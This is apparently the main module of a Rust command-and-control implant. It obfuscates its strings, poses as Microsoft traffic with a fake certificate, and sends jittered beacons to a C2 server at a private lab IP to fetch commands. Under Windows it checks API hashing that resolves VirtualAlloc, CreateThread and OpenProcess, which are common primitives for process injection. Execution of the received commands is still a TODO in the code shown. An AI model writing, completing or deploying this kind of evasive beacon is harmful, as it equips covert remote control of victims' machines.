mod communication;
mod evasion;

use commun::{BeaconPing, BeaconPong};
use obfstr::obfstr;
use rand::Rng;
use reqwest::Client;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

fn now_ts() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}

fn jitter_ms() -> u64 {
    rand::thread_rng().gen_range(0..4_000)
}

#[tokio::main]
async fn main() {
    #[cfg(windows)]
    validate_evasion();

    let c2_base = format!(
        "{}://{}:{}",
        obfstr!("https"),
        obfstr!("192.168.56.112"),
        443u16,
    );

    // Accepte le cert auto-signé du C2 (CN=update.microsoft.com)
    let client = Client::builder()
        .user_agent(obfstr!("Microsoft-CryptoAPI/10.0"))
        .timeout(Duration::from_secs(10))
        .danger_accept_invalid_certs(true)
        .build()
        .expect("http init");

    // Handshake X25519 — dérive la clé de session AES-256-GCM
    let _session_key = communication::http::handshake(&client, &c2_base).await;

    let ping_url = format!("{}{}", c2_base, obfstr!("/ping"));
    let mut beacon_id: u64 = 0;

    loop {
        beacon_id += 1;
        let ping = BeaconPing { id: beacon_id, ts: now_ts(), payload: None };

        match client.post(&ping_url).json(&ping).send().await {
            Ok(resp) => match resp.json::<BeaconPong>().await {
                Ok(pong) => {
                    if let Some(cmd) = pong.cmd {
                        // TODO VIR-29 : exécuter cmd via pipes Win32
                        let _ = cmd;
                    }
                }
                Err(e) => { let _ = e; }
            },
            Err(_) => {}
        }

        tokio::time::sleep(Duration::from_millis(5_000 + jitter_ms())).await;
    }
}

#[cfg(windows)]
fn validate_evasion() {
    use evasion::api_hashing::{resolve, H_CREATE_THREAD, H_LOAD_LIBRARY_A, H_OPEN_PROCESS, H_VIRTUAL_ALLOC};
    unsafe {
        let tests: &[(&str, Option<*const ()>)] = &[
            ("VirtualAlloc", resolve(b"kernel32.dll\0", H_VIRTUAL_ALLOC)),
            ("CreateThread", resolve(b"kernel32.dll\0", H_CREATE_THREAD)),
            ("OpenProcess",  resolve(b"kernel32.dll\0", H_OPEN_PROCESS)),
            ("LoadLibraryA", resolve(b"kernel32.dll\0", H_LOAD_LIBRARY_A)),
        ];
        for (name, ptr) in tests {
            assert!(ptr.is_some(), "EAT walk failed: {}", name);
        }
    }
}
